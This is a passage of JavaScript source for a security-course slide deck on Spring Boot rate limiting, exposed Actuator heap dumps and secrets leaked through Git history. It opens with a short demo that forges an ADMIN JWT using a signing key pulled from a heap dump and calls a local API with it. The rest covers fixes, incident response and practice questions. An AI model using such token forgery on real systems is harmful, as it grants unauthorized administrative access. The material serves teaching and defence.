console.log(dau + '.' + crypto.createHmac('sha256', process.argv[2])
  .update(dau).digest('base64url'));`, { sm: true, hl: [6, 7, 8] })}
${term(`$ GIA=$(node ky.mjs "<secret from heap.hprof>")   # sub=admin, roles=[ADMIN]
$ curl "/bookings?studentCode=SE180124" -H "Authorization: Bearer $GIA"
{"items":[{"id":18,"labCode":"IOT-01","studentCode":"SE180124",
  "startAt":"2030-03-03T01:00:00","status":"APPROVED","version":1}],"total":1}
HTTP 200`, { sm: true, hl: [5] })}
${box('Spring Security did not fail — secrecy did', 'JWT signature verification worked <b>100% correctly</b>. Once the HS256 signing key leaked from JVM memory, anyone could sign valid ' + c('ADMIN') + ' tokens.', 'do2')}`,
  },

  /* 12 — Fixing Actuator: port 8081 & minimal exposure (SVG) */
  {
    t: 'Fixing Actuator: minimal list, port 8081, ADMIN role',
    body: `
${actuatorFixSvg()}
${sql(`management.endpoints.web.exposure.include=health,info,metrics
management.server.port=8081
management.endpoint.health.show-details=when-authorized`, { lang: 'properties', sm: true, hl: [1, 2] })}
${two(
  box('Security chain & host heap dumps', 'Permit ' + c('/actuator/health') + '; require ' + c('ROLE_ADMIN') + ' on ' + c('/actuator/**') + '. Need a heap dump? Run ' + c('jcmd <pid> GC.heap_dump') + ' on the host — never over HTTP.', 'xanh'),
  box('After a heapdump leak', '<b>Rotate</b> the JWT signing key (a ' + c('kid') + ' header enables zero-downtime rotation), change the admin password, and review what else was in memory.', '')
)}`,
  },

  /* 13 — Part 3: secret in Git history (SVG + gitleaks) */
  {
    t: 'Part 3 — a secret "removed" from Git is still there',
    body: `
${gitHistorySvg()}
${term(`$ docker run --rm -v "$PWD":/repo zricethezav/gitleaks:latest git /repo --redact -v
Finding:     labflow.jwt.secret=REDACTED
RuleID:      generic-api-key
Entropy:     4.743300
File:        src/main/resources/application.properties
Line:        2
3:18AM INF 2 commits scanned.
3:18AM INF scanned ~168 bytes (168 bytes) in 54.4ms
3:18AM WRN leaks found: 1`, { sm: true, hl: [3, 4, 9] })}
<p style="font-size:20px;margin:0">Replacing the key with ${c('${LABFLOW_JWT_SECRET}')} cleans the working tree — anyone who clones the repo still gets Commit 1, forever.</p>`,
  },

  /* 14 — Secret leak response & prevention */
  {
    t: 'Secret leaked: rotate first, prevent forever',
    body: `
${vsd(
  `<p style="font-size:19px;margin:0"><b>"Delete the commit &amp; force push."</b> Once cloned or mirrored, rewriting history is cosmetic — the exposed key still works until invalidated.</p>`,
  `<p style="font-size:19px;margin:0"><b>"Rotate FIRST, audit, clean history LAST."</b> Treat any committed secret as public the moment it hits Git.</p>`,
  '✗ Wrong first reaction',
  '✓ Real incident response'
)}
${two(
  `<div><div class="tcap" style="font-size:19px">Incident steps — in exact order</div>${steps([
    '<b>Rotate immediately:</b> generate &amp; deploy a new key (plan ' + c('kid') + ' for overlap)',
    '<b>Audit &amp; revoke:</b> search logs for old-key use; invalidate refresh tokens',
    '<b>Externalise &amp; scan:</b> move to ' + c('${VAR}') + ' / secret manager + gitleaks',
    '<b>Optional cleanup:</b> ' + c('git filter-repo') + ' + force push, ask team to re-clone',
  ])}</div>`,
  box('Prevention built into workflow', '<ul style="margin:6px 0 0;font-size:19px;gap:6px"><li>Keep secrets in <b>env vars</b> or a <b>secret manager</b> (Vault, cloud stores)</li><li>Run <b>gitleaks</b> as a pre-commit hook and in CI</li><li>Enable <b>GitHub push protection</b> on the repository</li><li>This course repo runs gitleaks in CI — rule ' + c('curl-auth-user') + ' is why lessons write ' + c('curl -u an:$MAT_KHAU_AN') + '</li></ul>', 'lam')
)}`,
  },

  /* 15 — Hacker corner: VW/Cariad (2024) & Uber (2016) */
  {
    t: 'Hacker corner: Volkswagen (2024) &amp; Uber (2016)',
    giua: true,
    body: `
${icards([
  [icoAlert, 'Volkswagen / Cariad — Dec 2024', 'Chaos Computer Club researchers found an exposed Spring Boot <b>Actuator</b> on a Cariad app. The <b>heap dump</b> contained cloud storage credentials holding months of precise location data for <b>~800,000 electric cars</b> linked to owner names and contact details. Exact Part 2 chain: <i>open Actuator ⇒ heap dump ⇒ secrets ⇒ real data</i>.'],
  [icoKey, 'Uber — 2016', 'Attackers found <b>AWS access keys</b> in a private GitHub repo used by Uber engineers and downloaded data of <b>57 million riders &amp; drivers</b> from S3. Uber paid $100,000 and hid the breach for a year — leading to a <b>$148M settlement</b> and a criminal conviction of its former security chief. A secret in Git is public to anyone who can read the repo.'],
], 2, { fs: 20 })}
${box('What you do on every project', '<ul style="margin:4px 0 0;font-size:20px;gap:5px"><li><b>Rate limiting:</b> throttle login &amp; sensitive endpoints per account and per IP</li><li><b>Actuator:</b> private management port, minimal exposure list, zero HTTP heap dumps</li><li><b>Secrets:</b> keep outside code, scan in pre-commit &amp; CI, rotate immediately after any leak</li></ul>', 'xanh')}`,
  },

  /* 16 — Spring Boot vs Node.js & at work */
  {
    t: 'Compared with Node.js — and on the job',
    body: `
${bang(['Topic', 'Spring Boot', 'Node.js / Express'], [
  ['Rate limiting', c('Bucket4j') + ' filter; share state in <b>Redis</b> across instances', c('express-rate-limit') + '; same in-memory caveat → <b>Redis</b> store'],
  ['Client IP behind proxy', c('server.forward-headers-strategy') + ' (trust only your proxy)', c("app.set('trust proxy', 1)") + ' (only behind your proxy)'],
  ['Ops / debug exposure', 'Actuator ' + c('include=*') + ', ' + c('heapdump') + ', ' + c('env') + ', ' + c('mappings') + ', ' + c('loggers') + ', ' + c('shutdown'), 'Exposed ' + c('--inspect') + ' port (code execution), public ' + c('/debug') + ' or ' + c('/metrics')],
  ['Secrets in Git', c('application.properties') + ' committed → <b>gitleaks</b> catches it', c('.env') + ' committed to Git → <b>gitleaks</b> catches it too'],
], { co: 19, crit: true })}
${box('In real life &amp; SWP391 demos', '<ul style="margin:4px 0 0;font-size:19px;gap:5px"><li><b>Before your SWP391 defence:</b> curl ' + c('/actuator') + ' on your deployed API — tutorials often leave ' + c('include=*') + ' enabled.</li><li><b>Monitoring:</b> pull metrics from management port 8081 over the internal network, never public ' + c('permitAll') + '.</li><li><b>When a secret leaks at work:</b> the incident is not "delete the commit" — it is <b>rotate, audit logs, document</b>.</li></ul>', 'lam')}`,
  },

  /* 17 — Practice */
  {
    t: 'Practice: predict the outputs &amp; order the steps',
    giua: true,
    body: `
${steps([
  'Bucket4j on (<b>5/min</b> user, <b>20/min</b> IP): how many <b>401</b> and <b>429</b> does the 100-password loop get — does it reach line 87?',
  'Predict the result of <b>25 login attempts</b> on 25 different accounts from <b>one IP</b>.',
  'Profile ' + c('actdung') + ' (no token): predict the status of ' + c('/actuator/health') + ', ' + c('/env') + ', ' + c('/heapdump') + ' on ports <b>8080</b> and <b>8081</b>.',
  'List the <b>four steps</b> after gitleaks reports a committed JWT signing key, in exact order.',
])}
<p style="font-size:20px;margin:0;color:#555"><b>Done when:</b> predictions match the outputs, and your steps put key rotation first and history rewrite last.</p>
${box('Answers', '<div style="display:flex;flex-direction:column;gap:4px"><div><b>1)</b> 5 × 401 and 95 × 429 — line 87 is never tried (429 skips BCrypt).</div><div><b>2)</b> 20 × 401 then 5 × 429 (hits the per-IP cap of 20/min).</div><div><b>3)</b> Port 8080: <b>404, 401, 401</b> · Port 8081: <b>200, 401, 401</b>.</div><div><b>4)</b> Rotate signing key (plan ' + c('kid') + ') → check logs &amp; invalidate refresh tokens → move to ' + c('${VAR}') + '/secret manager + gitleaks in pre-commit &amp; CI → optional history rewrite &amp; re-clone.</div></div>', 'xanh')}`,
  },

  /* 18 — Check yourself (interview questions) */
  {
    t: 'Check yourself — interview questions',
    to: true,
    giua: true,
    body: `
<ol>
  <li>Why prefer <b>rate limiting</b> over hard account <b>lockout</b>, and what happens to in-memory buckets with 3 instances?</li>
  <li>Which <b>Actuator endpoints</b> are dangerous, and how do you expose Actuator safely in production?</li>
  <li>Where should secrets live in Spring Boot — and what is the <b>first</b> step after one is committed to Git?</li>
</ol>
${box('Answers', '<b>1)</b> Hard lockout lets attackers DoS any user; 3 JVMs multiply an in-memory budget by 3 → share buckets in Redis or limit at the gateway. <b>2)</b> ' + c('heapdump') + ', ' + c('env') + ', ' + c('configprops') + ', ' + c('mappings') + ', ' + c('beans') + ', ' + c('loggers') + ', ' + c('shutdown') + ' → expose only ' + c('health,info,metrics') + ' on private port 8081 behind ' + c('ROLE_ADMIN') + '. <b>3)</b> Env vars or a secret manager (' + c('${VAR}') + '); <b>rotate immediately</b> first.', 'xanh')}`,
  },

  /* 19 — Summary */
  {
    t: 'Summary',
    to: true,
    giua: true,
    body: `
<ul>
  <li><b>No limit:</b> try 87 in 6.5 s · <b>Bucket4j</b> (5/user, 20/IP) ⇒ 5 × 401, 95 × 429</li>
  <li><b>Limit, don't lock;</b> share buckets in Redis; trust only your proxy headers</li>
  <li><b>Open Actuator + heapdump:</b> 74 MB in 485 ms ⇒ JWT key ⇒ forged ADMIN (200)</li>
  <li><b>Safe Actuator:</b> expose ${c('health,info,metrics')} only on private port 8081 behind ${c('ROLE_ADMIN')} — never HTTP heap dumps</li>
  <li><b>Git history:</b> deleting a secret in commit 2 still leaves commit 1 (gitleaks: 1 leak in 2 commits) — <b>rotate first</b></li>
</ul>
${box('Go deeper', 'Spring Boot Actuator reference · Bucket4j docs · gitleaks<br><b>OWASP API4:2023 — Unrestricted Resource Consumption</b>', 'lam')}`,
  },
]);
